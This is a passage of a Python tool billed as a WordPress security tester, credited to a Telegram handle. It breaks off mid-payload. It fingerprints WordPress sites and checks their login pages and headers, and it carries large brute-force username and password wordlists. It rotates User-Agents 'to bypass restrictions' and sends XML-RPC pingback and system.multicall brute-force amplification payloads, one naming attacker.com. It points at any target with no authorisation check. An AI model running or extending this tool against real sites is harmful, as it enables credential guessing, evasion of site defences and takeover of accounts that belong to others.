#!/usr/bin/env python3
"""
WordPress Security Tester v3.5
Advanced WordPress Security Assessment Tool
Created by: @silent_mimi
Telegram: @silent_mimi
"""

import requests
import urllib.parse
import re
import os
import sys
import json
import time
import threading
import random
import hashlib
import base64
import socket
import ssl
from datetime import datetime
from bs4 import BeautifulSoup
from concurrent.futures import ThreadPoolExecutor, as_completed
import colorama
from colorama import Fore, Style, Back
import argparse

# Initialize colorama for colored terminal output
colorama.init(autoreset=True)

# Disable SSL warnings
requests.packages.urllib3.disable_warnings()

class WordPressSecurityTester:
    def __init__(self, base_url, method='GET', proxies=None, user_agent=None, delay=0, timeout=15):
        self.base_url = base_url.rstrip('/')
        self.method = method
        self.proxies = proxies
        self.user_agent = user_agent or "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
        self.delay = delay  # Delay between requests
        self.timeout = timeout
        self.session = requests.Session()
        self.lock = threading.Lock()
        
        # Telegram ID
        self.creator = "@silent_mimi"
        self.telegram = "@silent_mimi"
        
        # WordPress specific paths
        self.wp_paths = {
            'login': '/wp-login.php',
            'admin': '/wp-admin/',
            'xmlrpc': '/xmlrpc.php',
            'rest_api': '/wp-json/wp/v2/',
            'admin_ajax': '/wp-admin/admin-ajax.php',
            'install': '/wp-admin/install.php',
            'upgrade': '/wp-admin/upgrade.php',
            'signup': '/wp-signup.php',
            'trackback': '/wp-trackback.php',
            'comments_post': '/wp-comments-post.php',
            'wp_cron': '/wp-cron.php',
            'wp_mail': '/wp-mail.php',
            'atom': '/atom/',
            'rdf': '/rdf/',
            'rss': '/rss/',
            'rss2': '/rss2/',
            'feed': '/feed/'
        }
        
        # Results storage
        self.results = {
            "WordPress Detection": [],
            "WordPress Login Tests": [],
            "Brute Force Results": [],
            "Security Headers": [],
            "Directory Listing": [],
            "Information Disclosure": [],
            "XML-RPC Tests": [],
            "REST API Tests": [],
            "Admin AJAX Tests": [],
            "Common Vulnerabilities": [],
            "File Upload Tests": [],
            "Password Strength Tests": [],
            "Login Limits Tests": [],
            "SSL_HTTPS Tests": [],
            "Cookie Security Tests": [],
            "Plugin Detection": [],
            "Theme Detection": [],
            "SQL Injection Tests": [],
            "XSS Tests": [],
            "CSRF Tests": [],
            "SSRF Tests": [],
            "LFI_RFI Tests": [],
            "Command Injection Tests": [],
            "Admin Panel Tests": [],
            "Found Credentials": [],
            "Valid Usernames": [],
            "Security Score": 0,
            "Test Statistics": {
                "total_tests": 0,
                "passed": 0,
                "failed": 0,
                "warnings": 0
            }
        }
        
        # Default wordlists
        self.default_usernames = [
            'admin', 'administrator', 'wordpress', 'wpadmin', 'user', 'test', 
            'editor', 'author', 'contributor', 'subscriber', 'superadmin',
            'manager', 'webmaster', 'sysadmin', 'root', 'webadmin', 'siteadmin',
            'blogadmin', 'admin1', 'admin2', 'admin3', 'web', 'website', 'owner',
            'wp', 'wp_user', 'demo', 'demo1', 'demo2', 'testuser', 'test1', 'test2'
        ]
        
        self.default_passwords = [
            'admin', 'admin123', 'password', '123456', 'wordpress', 'qwerty',
            'letmein', 'welcome', 'monkey', 'password123', '12345678', '123456789',
            'admin@123', 'admin1234', 'P@ssw0rd', 'P@ssword123', '123123', '12345',
            '1234567', '1234567890', 'abc123', 'dragon', 'football', 'baseball',
            'superman', 'master', 'hello', 'michael', 'charlie', 'jennifer',
            'sunshine', 'love', 'trustno1', 'shadow', 'ashley', 'mustang',
            'access', 'flower', 'jesus', 'ninja', 'password1', 'qwerty123',
            'welcome123', 'admin123!', 'admin@2024', 'admin@2023', 'admin@2022',
            'Password123', 'Password123!', 'Password@123', 'Admin@2024', 'Admin@123'
        ]
        
        # Advanced password patterns
        self.advanced_passwords = [
            # Common patterns
            'admin123', 'admin1234', 'admin12345', 'admin123456',
            'password123', 'password1234', 'password12345',
            'qwerty123', 'qwerty1234', 'qwerty12345',
            'welcome123', 'welcome1234', 'welcome12345',
            # Year patterns
            'admin2024', 'admin2023', 'admin2022', 'admin2021', 'admin2020',
            'password2024', 'password2023', 'password2022',
            # Special character patterns
            'Admin@123', 'Admin#123', 'Admin$123', 'Admin%123',
            'Admin!123', 'Admin&123', 'Admin*123',
            # Simple variations
            'Admin123!@#', 'Admin123$%^', 'Admin123&*()',
            'Admin123456!', 'Admin123456@', 'Admin123456#',
            # Common admin passwords
            'administrator', 'administrator123', 'administrator@123',
            'wpadmin', 'wpadmin123', 'wpadmin@123',
            'superadmin', 'superadmin123', 'superadmin@123',
            # Month-based passwords
            'adminjan', 'adminfeb', 'adminmar', 'adminapr', 'adminmay',
            'adminjun', 'adminjul', 'adminaug', 'adminsep', 'adminoct',
            'adminnov', 'admindec',
            # Season-based passwords
            'adminsummer', 'adminwinter', 'adminspring', 'adminautumn',
            'adminsummer123', 'adminwinter123',
            # Company name variations
            'companyname', 'companyname123', 'companyname@123',
            'companyadmin', 'companyadmin123',
            # Common weak passwords
            'letmein123', 'letmein2024', 'letmein@123',
            'welcomeadmin', 'welcomeadmin123',
            'test123', 'test1234', 'test12345',
            'demo123', 'demo1234', 'demo12345',
            'user123', 'user1234', 'user12345',
            # Number sequences
            '123456789', '987654321', '11223344', '11111111', '22222222',
            '33333333', '44444444', '55555555', '66666666', '77777777',
            '88888888', '99999999', '00000000',
            # Keyboard patterns
            'qwertyuiop', 'asdfghjkl', 'zxcvbnm', 'qazwsxedc', '1qaz2wsx',
            '1q2w3e4r', '1q2w3e4r5t', 'q1w2e3r4', 'q1w2e3r4t5',
            # Date patterns
            '01012024', '01012023', '01012022', '12312024', '12312023',
            '01011970', '01011980', '01011990', '01012000',
            # Phone patterns
            '1234567890', '0987654321', '1112223333',
            # Simple words with numbers
            'password1', 'password2', 'password3', 'password4',
            'admin1', 'admin2', 'admin3', 'admin4',
            'user1', 'user2', 'user3', 'user4',
            'test1', 'test2', 'test3', 'test4',
            # Common name patterns
            'john123', 'john2024', 'john@123',
            'smith123', 'smith2024', 'smith@123',
            'james123', 'james2024', 'james@123',
            'robert123', 'robert2024', 'robert@123',
            'michael123', 'michael2024', 'michael@123',
            'david123', 'david2024', 'david@123',
            'mary123', 'mary2024', 'mary@123',
            'jane123', 'jane2024', 'jane@123',
            'sarah123', 'sarah2024', 'sarah@123',
            'lisa123', 'lisa2024', 'lisa@123',
            # Color-based passwords
            'red123', 'blue123', 'green123', 'yellow123', 'black123', 'white123',
            # Animal-based passwords
            'cat123', 'dog123', 'bird123', 'fish123', 'lion123', 'tiger123',
            # City-based passwords
            'london123', 'paris123', 'newyork123', 'tokyo123', 'berlin123',
            # Sports-based passwords
            'football123', 'basketball123', 'baseball123', 'soccer123',
            # Music-based passwords
            'music123', 'rock123', 'pop123', 'jazz123',
            # Season + year
            'summer2024', 'winter2024', 'spring2024', 'autumn2024',
            # Month + year
            'january2024', 'february2024', 'march2024', 'april2024',
            'may2024', 'june2024', 'july2024', 'august2024',
            'september2024', 'october2024', 'november2024', 'december2024'
        ]
        
        # Combined passwords
        self.default_passwords = list(set(self.default_passwords + self.advanced_passwords))
        
        # Loaded wordlists
        self.username_list = []
        self.password_list = []
        
        # Brute force configuration
        self.max_workers = 10
        self.max_attempts = None
        self.stop_on_success = True
        
        # Output directory
        self.output_dir = os.path.join(os.getcwd(), "wp_security_results")
        os.makedirs(self.output_dir, exist_ok=True)
        
        # Create subdirectories
        self.wordlists_dir = os.path.join(self.output_dir, "wordlists")
        self.reports_dir = os.path.join(self.output_dir, "reports")
        os.makedirs(self.wordlists_dir, exist_ok=True)
        os.makedirs(self.reports_dir, exist_ok=True)
        
        # Save default wordlists
        self.save_default_wordlists()
        
        # Session headers
        self.session.headers.update({
            'User-Agent': self.user_agent,
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1',
            'Cache-Control': 'no-cache',
            'Pragma': 'no-cache'
        })
        
        if proxies:
            self.session.proxies.update(proxies)
        
        # Test counters
        self.test_counter = 0

    def print_banner(self):
        """Display banner"""
        banner = f"""
{Fore.CYAN}
╔══════════════════════════════════════════════════════════════════════════════╗
║                    WORDPRESS SECURITY TESTER v3.5                           ║
║                     Advanced Security Assessment Tool                        ║
║                       Created by: {self.creator}                            ║
║                       Telegram: {self.telegram}                             ║
╚══════════════════════════════════════════════════════════════════════════════╝
{Style.RESET_ALL}
{Fore.YELLOW}Target:{Fore.WHITE} {self.base_url}
{Fore.YELLOW}Time:{Fore.WHITE} {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}
{Fore.YELLOW}User Agent:{Fore.WHITE} {self.user_agent[:50]}
{Fore.YELLOW}Proxy:{Fore.WHITE} {self.proxies if self.proxies else 'None'}
{Fore.YELLOW}Delay:{Fore.WHITE} {self.delay}s
{Fore.YELLOW}Timeout:{Fore.WHITE} {self.timeout}s
{Fore.YELLOW}Max Workers:{Fore.WHITE} {self.max_workers}
{Style.RESET_ALL}
        """
        print(banner)

    def print_test_header(self, test_name):
        """Print test header"""
        self.test_counter += 1
        print(f"\n{Fore.CYAN}╔{'═' * 70}╗")
        print(f"║ {Fore.WHITE}TEST {self.test_counter:02d}: {test_name:60}{Fore.CYAN} ║")
        print(f"╚{'═' * 70}╝{Style.RESET_ALL}")

    def print_result(self, status, message, url="", details="", payload=""):
        """Print test result with colors"""
        timestamp = datetime.now().strftime("%H:%M:%S")
        
        if status == "SUCCESS":
            color = Fore.GREEN
            symbol = "✓"
            with self.lock:
                self.results["Test Statistics"]["passed"] += 1
        elif status == "FAILED":
            color = Fore.RED
            symbol = "✗"
            with self.lock:
                self.results["Test Statistics"]["failed"] += 1
        elif status == "WARNING":
            color = Fore.YELLOW
            symbol = "⚠"
            with self.lock:
                self.results["Test Statistics"]["warnings"] += 1
        else:
            color = Fore.BLUE
            symbol = "ℹ"
        
        with self.lock:
            self.results["Test Statistics"]["total_tests"] += 1
        
        result_line = f"{Fore.WHITE}[{timestamp}] {color}[{symbol}] {message}{Style.RESET_ALL}"
        
        if url:
            result_line += f"\n     {Fore.CYAN}↳ URL: {url}{Style.RESET_ALL}"
        
        if details:
            result_line += f"\n     {Fore.WHITE}↳ Details: {details}{Style.RESET_ALL}"
        
        if payload:
            result_line += f"\n     {Fore.MAGENTA}↳ Payload: {payload}{Style.RESET_ALL}"
        
        print(result_line)
        return result_line

    def save_default_wordlists(self):
        """Save default wordlists to files"""
        # Save default usernames
        username_file = os.path.join(self.wordlists_dir, "default_usernames.txt")
        with open(username_file, 'w', encoding='utf-8') as f:
            f.write('\n'.join(self.default_usernames))
        
        # Save default passwords
        password_file = os.path.join(self.wordlists_dir, "default_passwords.txt")
        with open(password_file, 'w', encoding='utf-8') as f:
            f.write('\n'.join(self.default_passwords))
        
        # Save advanced passwords
        advanced_file = os.path.join(self.wordlists_dir, "advanced_passwords.txt")
        with open(advanced_file, 'w', encoding='utf-8') as f:
            f.write('\n'.join(self.advanced_passwords))
        
        # Create comprehensive wordlist
        comprehensive_file = os.path.join(self.wordlists_dir, "comprehensive_passwords.txt")
        all_passwords = list(set(self.default_passwords + self.advanced_passwords + [
            '123123', '12345', '1234567', '1234567890', 'abc123',
            'dragon', 'football', 'baseball', 'superman', 'master',
            'hello', 'michael', 'charlie', 'jennifer', 'sunshine',
            'love', 'trustno1', 'shadow', 'ashley', 'mustang',
            'access', 'flower', 'jesus', 'michael', 'ninja',
            'password1', 'qwerty123', 'admin123', 'welcome123',
            'admin@123', 'P@ssw0rd', 'Passw0rd', 'P@ssword'
        ]))
        with open(comprehensive_file, 'w', encoding='utf-8') as f:
            f.write('\n'.join(all_passwords))

    def add_delay(self):
        """Add delay between requests if specified"""
        if self.delay > 0:
            time.sleep(self.delay)

    def send_request(self, url, params=None, data=None, headers=None, method=None, 
                    cookies=None, timeout=None, allow_redirects=False, verify=False, 
                    json_data=None, files=None):
        """Send HTTP request with error handling"""
        try:
            self.add_delay()
            
            if timeout is None:
                timeout = self.timeout
            
            request_method = method or self.method
            
            req_headers = self.session.headers.copy()
            if headers:
                req_headers.update(headers)
            
            # Rotate User-Agents to bypass restrictions
            user_agents = [
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
                "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
                "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
                "Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1",
                "Mozilla/5.0 (iPad; CPU OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1",
                "Mozilla/5.0 (Linux; Android 13; SM-S901U) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36"
            ]
            req_headers['User-Agent'] = random.choice(user_agents)
            
            # Add referer if not present
            if 'Referer' not in req_headers:
                req_headers['Referer'] = self.base_url
            
            kwargs = {
                'headers': req_headers,
                'cookies': cookies,
                'timeout': timeout,
                'allow_redirects': allow_redirects,
                'verify': verify
            }
            
            if request_method.upper() == 'GET':
                kwargs['params'] = params
                response = self.session.get(url, **kwargs)
            elif request_method.upper() == 'POST':
                if json_data:
                    kwargs['json'] = json_data
                elif files:
                    kwargs['files'] = files
                    kwargs['data'] = data
                else:
                    kwargs['data'] = data
                response = self.session.post(url, **kwargs)
            elif request_method.upper() == 'PUT':
                response = self.session.put(url, data=data, **kwargs)
            elif request_method.upper() == 'DELETE':
                response = self.session.delete(url, **kwargs)
            elif request_method.upper() == 'HEAD':
                response = self.session.head(url, **kwargs)
            else:
                response = self.session.request(request_method, url, **kwargs)
            
            return response
            
        except requests.exceptions.Timeout:
            self.print_result("FAILED", f"Request timeout after {timeout}s", url)
            return None
        except requests.exceptions.ConnectionError:
            self.print_result("FAILED", f"Connection error", url)
            return None
        except requests.exceptions.TooManyRedirects:
            self.print_result("FAILED", f"Too many redirects", url)
            return None
        except requests.exceptions.RequestException as e:
            self.print_result("FAILED", f"Request error: {str(e)[:50]}", url)
            return None
        except Exception as e:
            self.print_result("FAILED", f"Unexpected error: {str(e)[:50]}", url)
            return None

    def detect_wordpress(self):
        """Detect if site is running WordPress"""
        self.print_test_header("WordPress Detection")
        
        indicators = [
            ('/wp-content/', 'wp-content directory'),
            ('/wp-includes/', 'wp-includes directory'),
            ('wp-json', 'REST API'),
            ('generator" content="WordPress', 'WordPress generator tag'),
            ('/xmlrpc.php', 'XML-RPC endpoint'),
            ('id="wpadminbar"', 'WordPress admin bar'),
            ('wp-', 'WordPress class/id prefix'),
            ('WordPress', 'WordPress text in source'),
            ('wp-login.php', 'Login page reference'),
            ('wp-admin/', 'Admin panel reference')
        ]
        
        response = self.send_request(self.base_url)
        wp_detected = False
        wp_version = "Unknown"
        wp_details = {}
        
        if response:
            content = response.text
            for indicator, description in indicators:
                if indicator in content:
                    self.print_result("SUCCESS", f"WordPress indicator found: {description}", self.base_url)
                    wp_detected = True
            
            # Check for WordPress version
            version_patterns = [
                r'generator" content="WordPress (\d+\.\d+(?:\.\d+)?)',
                r'wp-includes/js/wp-embed\.js\?ver=(\d+\.\d+(?:\.\d+)?)',
                r'wp-includes/css/dist/block-library/style\.min\.css\?ver=(\d+\.\d+(?:\.\d+)?)',
                r'WordPress (\d+\.\d+(?:\.\d+)?)',
                r'wp-includes/js/jquery/jquery\.js\?ver=(\d+\.\d+(?:\.\d+)?)'
            ]
            
            for pattern in version_patterns:
                match = re.search(pattern, content)
                if match:
                    wp_version = match.group(1)
                    self.print_result("INFO", f"WordPress version detected: {wp_version}", self.base_url)
                    break
            
            # Check for common WordPress files
            wp_files = [
                ('/wp-login.php', 'Login page'),
                ('/readme.html', 'Readme file'),
                ('/license.txt', 'License file'),
                ('/wp-config-sample.php', 'Config sample'),
                ('/wp-admin/install.php', 'Install page'),
                ('/wp-signup.php', 'Signup page'),
                ('/wp-trackback.php', 'Trackback'),
                ('/wp-cron.php', 'Cron endpoint')
            ]
            
            for wp_file, description in wp_files:
                file_url = self.base_url + wp_file
                file_response = self.send_request(file_url)
                if file_response and file_response.status_code == 200:
                    self.print_result("INFO", f"WordPress file accessible: {description}", file_url)
                    wp_detected = True
            
            # Extract meta information
            soup = BeautifulSoup(content, 'html.parser')
            
            # Get title
            title_tag = soup.find('title')
            if title_tag:
                wp_details['title'] = title_tag.get_text(strip=True)
                self.print_result("INFO", f"Site title: {wp_details['title']}", self.base_url)
            
            # Get meta description
            meta_desc = soup.find('meta', attrs={'name': 'description'})
            if meta_desc and meta_desc.get('content'):
                wp_details['description'] = meta_desc['content'][:100]
                self.print_result("INFO", f"Meta description: {wp_details['description']}...", self.base_url)
            
            # Get generator
            meta_gen = soup.find('meta', attrs={'name': 'generator'})
            if meta_gen and meta_gen.get('content'):
                wp_details['generator'] = meta_gen['content']
                self.print_result("INFO", f"Generator: {wp_details['generator']}", self.base_url)
        
        if not wp_detected:
            self.print_result("FAILED", "WordPress not detected or hidden", self.base_url)
            return False
        
        wp_details['version'] = wp_version
        wp_details['detected'] = True
        self.save_result("WordPress Detection", f"WordPress detected - Version: {wp_version}")
        return True

    def test_wp_login_exists(self):
        """Test if WordPress login page exists"""
        self.print_test_header("WordPress Login Page Check")
        login_url = self.base_url + self.wp_paths['login']
        
        self.print_result("INFO", f"Testing login page: {login_url}")
        
        response = self.send_request(login_url)
        
        if response:
            if response.status_code == 200:
                content = response.text.lower()
                
                # Check for login page indicators
                login_indicators = [
                    ('wp-login.php', 'WP login page'),
                    ('user_login', 'Login input field'),
                    ('user_pass', 'Password input field'),
                    ('loginform', 'Login form ID'),
                    ('wp-submit', 'Submit button'),
                    ('lost your password', 'Password recovery'),
                    ('rememberme', 'Remember me checkbox')
                ]
                
                found_indicators = []
                for indicator, description in login_indicators:
                    if indicator in content:
                        found_indicators.append(description)
                
                if len(found_indicators) >= 3:
                    self.print_result("SUCCESS", "WordPress login page accessible", login_url,
                                    f"Indicators found: {', '.join(found_indicators[:5])}")
                    
                    # Extract useful information
                    soup = BeautifulSoup(response.text, 'html.parser')
                    
                    # Check for login form
                    forms = soup.find_all('form')
                    login_form_found = False
                    for form in forms:
                        form_id = form.get('id', '')
                        form_class = form.get('class', [])
                        form_action = form.get('action', '')
                        
                        if 'loginform' in form_id or 'login' in form_id.lower():
                            login_form_found = True
                            break
                        if any('login' in str(c).lower() for c in form_class):
                            login_form_found = True
                            break
                    
                    if login_form_found:
                        self.print_result("INFO", "Login form found with proper structure", login_url)
                    
                    # Check for error messages
                    error_elements = soup.find_all(class_=re.compile(r'error|message|notice', re.I))
                    if error_elements:
                        for error in error_elements[:2]:
                            error_text = error.get_text(strip=True)
                            if error_text:
                                self.print_result("INFO", f"Login page message: {error_text[:80]}", login_url)
                    
                    # Check for security features
                    security_features = []
                    
                    # Check for nonce field
                    if 'wp_nonce' in response.text:
                        security_features.append("Nonce field present")
                    
                    # Check for brute force protection
                    if 'too many' in content or 'locked' in content:
                        security_features.append("Brute force protection mentioned")
                    
                    # Check for CAPTCHA
                    if 'captcha' in content or 'recaptcha' in content:
                        security_features.append("CAPTCHA detected")
                    
                    if security_features:
                        self.print_result("INFO", f"Security features: {', '.join(security_features)}", login_url)
                    
                    return True
                else:
                    self.print_result("WARNING", "Page exists but may not be WordPress login", login_url,
                                    f"Only {len(found_indicators)} indicators found")
                    return False
            elif response.status_code == 403:
                self.print_result("SUCCESS", "Login page blocked (403 Forbidden)", login_url)
                return False
            elif response.status_code == 404:
                self.print_result("FAILED", "Login page not found (404)", login_url)
                return False
            elif response.status_code in [301, 302]:
                location = response.headers.get('Location', '')
                self.print_result("WARNING", f"Login page redirects to: {location}", login_url)
                return False
            elif response.status_code == 500:
                self.print_result("WARNING", "Login page returns 500 Internal Server Error", login_url)
                return False
            else:
                self.print_result("WARNING", f"Login page returned status {response.status_code}", login_url)
                return False
        else:
            self.print_result("FAILED", "Could not access login page", login_url)
            return False

    def test_wp_admin_panel(self):
        """Test WordPress admin panel accessibility"""
        self.print_test_header("WordPress Admin Panel Check")
        admin_url = self.base_url + self.wp_paths['admin']
        
        self.print_result("INFO", f"Testing admin panel: {admin_url}")
        
        response = self.send_request(admin_url, allow_redirects=True)
        
        if response:
            final_url = response.url
            
            if response.status_code in [301, 302]:
                location = response.headers.get('Location', '')
                if 'wp-login.php' in location or 'wp-login.php' in final_url:
                    self.print_result("SUCCESS", "Admin panel redirects to login (secured)", admin_url,
                                    f"Redirected to: {final_url}")
                elif 'admin' in location.lower() or 'admin' in final_url.lower():
                    self.print_result("WARNING", f"Admin panel redirects to: {final_url}", admin_url)
                else:
                    self.print_result("INFO", f"Admin panel redirects to: {final_url}", admin_url)
            
            elif response.status_code == 200:
                content_lower = response.text.lower()
                admin_indicators = [
                    'wp-admin', 'dashboard', 'admin-menu', 'adminbar', 'admin page',
                    'screen options', 'at a glance', 'howdy,', 'activity',
                    'quick draft', 'wordpress events', 'wordpress news'
                ]
                
                found_indicators = []
                for indicator in admin_indicators:
                    if indicator in content_lower:
                        found_indicators.append(indicator)
                
                if found_indicators:
                    self.print_result("FAILED", "Admin panel accessible without authentication!", admin_url,
                                    f"CRITICAL: Admin panel is publicly accessible - Indicators: {', '.join(found_indicators[:5])}")
                    
                    # Extract admin information
                    soup = BeautifulSoup(response.text, 'html.parser')
                    
                    # Get admin page title
                    title = soup.find('title')
                    if title:
                        title_text = title.get_text(strip=True)
                        self.print_result("INFO", f"Admin page title: {title_text}", admin_url)
                    
                    # Check for version info
                    version_info = soup.find(string=re.compile(r'wordpress.*version', re.I))
                    if version_info:
                        self.print_result("INFO", f"Version info found: {version_info.strip()[:80]}", admin_url)
                    
                    # Check for user info
                    user_elements = soup.find_all(class_=re.compile(r'user|profile', re.I))
                    for element in user_elements[:3]:
                        text = element.get_text(strip=True)
                        if text and len(text) < 100:
                            self.print_result("INFO", f"User info: {text}", admin_url)
                else:
                    self.print_result("SUCCESS", "Admin panel not accessible without auth", admin_url)
            
            elif response.status_code == 403:
                self.print_result("SUCCESS", "Admin panel blocked (403 Forbidden)", admin_url)
            elif response.status_code == 404:
                self.print_result("WARNING", "Admin panel not found (404)", admin_url)
            elif response.status_code == 500:
                self.print_result("WARNING", "Admin panel returns 500 Internal Server Error", admin_url)
            elif response.status_code == 401:
                self.print_result("SUCCESS", "Admin panel requires authentication (401)", admin_url)
            else:
                self.print_result("INFO", f"Admin panel returned status {response.status_code}", admin_url)
        else:
            self.print_result("FAILED", "Could not access admin panel", admin_url)

    def check_security_headers(self):
        """Check security headers on WordPress site"""
        self.print_test_header("Security Headers Check")
        
        response = self.send_request(self.base_url)
        
        if response:
            headers = response.headers
            
            security_checks = {
                'X-Frame-Options': {
                    'description': 'Prevents clickjacking',
                    'recommended': ['DENY', 'SAMEORIGIN'],
                    'severity': 'HIGH',
                    'example': 'X-Frame-Options: SAMEORIGIN'
                },
                'X-Content-Type-Options': {
                    'description': 'Prevents MIME type sniffing',
                    'recommended': ['nosniff'],
                    'severity': 'MEDIUM',
                    'example': 'X-Content-Type-Options: nosniff'
                },
                'X-XSS-Protection': {
                    'description': 'XSS protection',
                    'recommended': ['1; mode=block'],
                    'severity': 'MEDIUM',
                    'example': 'X-XSS-Protection: 1; mode=block'
                },
                'Content-Security-Policy': {
                    'description': 'Content Security Policy',
                    'recommended': ['default-src', 'script-src', 'style-src'],
                    'severity': 'HIGH',
                    'example': 'Content-Security-Policy: default-src \'self\''
                },
                'Strict-Transport-Security': {
                    'description': 'HTTPS enforcement',
                    'recommended': ['max-age='],
                    'severity': 'HIGH',
                    'example': 'Strict-Transport-Security: max-age=31536000; includeSubDomains'
                },
                'Referrer-Policy': {
                    'description': 'Referrer information control',
                    'recommended': ['no-referrer', 'strict-origin-when-cross-origin', 'same-origin'],
                    'severity': 'MEDIUM',
                    'example': 'Referrer-Policy: strict-origin-when-cross-origin'
                },
                'Permissions-Policy': {
                    'description': 'Permissions policy control',
                    'recommended': [],
                    'severity': 'LOW',
                    'example': 'Permissions-Policy: camera=(), microphone=(), geolocation=()'
                },
                'X-Powered-By': {
                    'description': 'Server technology disclosure',
                    'recommended': [],  # Should not be present
                    'severity': 'LOW',
                    'example': 'Should not be present'
                },
                'Server': {
                    'description': 'Server version disclosure',
                    'recommended': [],  # Should not reveal version
                    'severity': 'LOW',
                    'example': 'Server: nginx (generic)'
                }
            }
            
            headers_score = 0
            total_checks = len(security_checks)
            
            print(f"{Fore.YELLOW}[+] Checking security headers...{Style.RESET_ALL}")
            
            for header, info in security_checks.items():
                if header in headers:
                    header_value = headers[header]
                    
                    if header in ['X-Powered-By', 'Server']:
                        # These headers should not be present or should be generic
                        if header_value and len(header_value) > 0:
                            # Check if it reveals too much information
                            if any(word in header_value.lower() for word in ['version', 'v.', 'php', 'apache', 'nginx']):
                                self.print_result("WARNING", f"{header}: {header_value}", 
                                                info['description'], f"Severity: {info['severity']} - Reveals server information")
                            else:
                                self.print_result("SUCCESS", f"{header}: {header_value}", 
                                                info['description'], f"Severity: {info['severity']}")
                                headers_score += 1
                    else:
                        is_recommended = False
                        if info['recommended']:
                            is_recommended = any(rec.lower() in header_value.lower() for rec in info['recommended'])
                        
                        if is_recommended or (not info['recommended'] and header_value):
                            self.print_result("SUCCESS", f"{header}: {header_value}", 
                                            info['description'], f"Severity: {info['severity']}")
                            headers_score += 1
                        else:
                            self.print_result("WARNING", f"{header}: {header_value}", 
                                            info['description'], f"Severity: {info['severity']} - Value not optimal")
                else:
                    if header in ['X-Powered-By', 'Server']:
                        self.print_result("SUCCESS", f"{header} header not present", info['description'])
                        headers_score += 1
                    else:
                        self.print_result("FAILED", f"{header} header missing", 
                                        info['description'], f"Severity: {info['severity']}")
            
            # Calculate headers score
            if total_checks > 0:
                headers_percentage = (headers_score / total_checks) * 100
                self.print_result("INFO", f"Security Headers Score: {headers_percentage:.1f}%", 
                                f"{headers_score}/{total_checks} headers properly configured")
                
                if headers_percentage >= 85:
                    self.print_result("SUCCESS", "Excellent security headers configuration")
                elif headers_percentage >= 70:
                    self.print_result("WARNING", "Good security headers configuration")
                elif headers_percentage >= 50:
                    self.print_result("WARNING", "Moderate security headers configuration")
                else:
                    self.print_result("FAILED", "Poor security headers configuration")
                
                # Save results
                self.save_result("Security Headers", f"Score: {headers_percentage:.1f}% ({headers_score}/{total_checks})")
        else:
            self.print_result("FAILED", "Could not retrieve headers", self.base_url)

    def test_xmlrpc(self):
        """Test XML-RPC interface vulnerabilities"""
        self.print_test_header("XML-RPC Interface Test")
        xmlrpc_url = self.base_url + self.wp_paths['xmlrpc']
        
        self.print_result("INFO", f"Testing XML-RPC endpoint: {xmlrpc_url}")
        
        response = self.send_request(xmlrpc_url)
        
        if response:
            if response.status_code == 200:
                if 'XML-RPC server accepts POST requests only' in response.text:
                    self.print_result("WARNING", "XML-RPC is enabled", xmlrpc_url, 
                                    "Potential DDoS/brute force vector")
                    
                    # Test for pingback vulnerability
                    self.print_result("INFO", "Testing pingback vulnerability...")
                    pingback_payload = """<?xml version="1.0" encoding="utf-8"?>
<methodCall>
<methodName>pingback.ping</methodName>
<params>
<param><value><string>http://attacker.com/target</string></value></param>
<param><value><string>http://victim.com/post</string></value></param>
</params>
</methodCall>"""
                    
                    pingback_response = self.send_request(
                        xmlrpc_url, 
                        data=pingback_payload,
                        headers={'Content-Type': 'application/xml'},
                        method='POST'
                    )
                    
                    if pingback_response:
                        response_text = pingback_response.text
                        if 'pingback' in response_text and 'faultCode' not in response_text:
                            self.print_result("FAILED", "XML-RPC pingback enabled", xmlrpc_url, 
                                            "SSRF vulnerability - disable immediately")
                            self.save_result("XML-RPC Tests", "Pingback vulnerable")
                        elif 'faultCode' in response_text:
                            fault_match = re.search(r'<faultString>([^<]+)</faultString>', response_text)
                            if fault_match:
                                self.print_result("SUCCESS", f"Pingback blocked: {fault_match.group(1)}", xmlrpc_url)
                            else:
                                self.print_result("SUCCESS", "XML-RPC pingback disabled or blocked", xmlrpc_url)
                        else:
                            self.print_result("SUCCESS", "XML-RPC pingback appears disabled", xmlrpc_url)
                    
                    # Test for system.multicall (brute force amplification)
                    self.print_result("INFO", "Testing system.multicall vulnerability...")
                    multicall_payload = """<?xml version="1.0"?>
<methodCall>
<methodName>system.multicall</methodName>
<params>
<param>
<value>
<array>
<data>
<value><struct>
<member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member>
<member><name>params</name>
<value>
<array>
<data>
<value><string>admin</string></value>
<value><string>password123</string></value>
</data>
</array>
</value>
</member>
</struct></value>
</data>
</array>
</value>
</param>
</params>
</methodCall>"""
                    
                    multicall_response = self.send_request(
                        xmlrpc_url,
                        data=multicall_payload,
                        headers={'Content-Type': 'application/xml'},
                        method='POST'
                    )
                    
                    if multicall_response:
                        if 'multicall' in multicall_response.text and 'faultCode' not in multicall_response.text:
                            self.print_result("FAILED", "system.multicall enabled", xmlrpc_url, 
                                            "Brute force amplification vulnerability")
                            self.save_result("XML-RPC Tests", "system.multicall vulnerable")
                        else:
                            self.print_result("SUCCESS", "system.multicall disabled or blocked", xmlrpc_url)
                    
                    # Test for wp.getUsersBlogs (user enumeration)
                    self.print_result("INFO", "Testing user enumeration via XML-RPC...")
                    user_enum_payload = """<?xml version="1.0"?>
<methodCall>
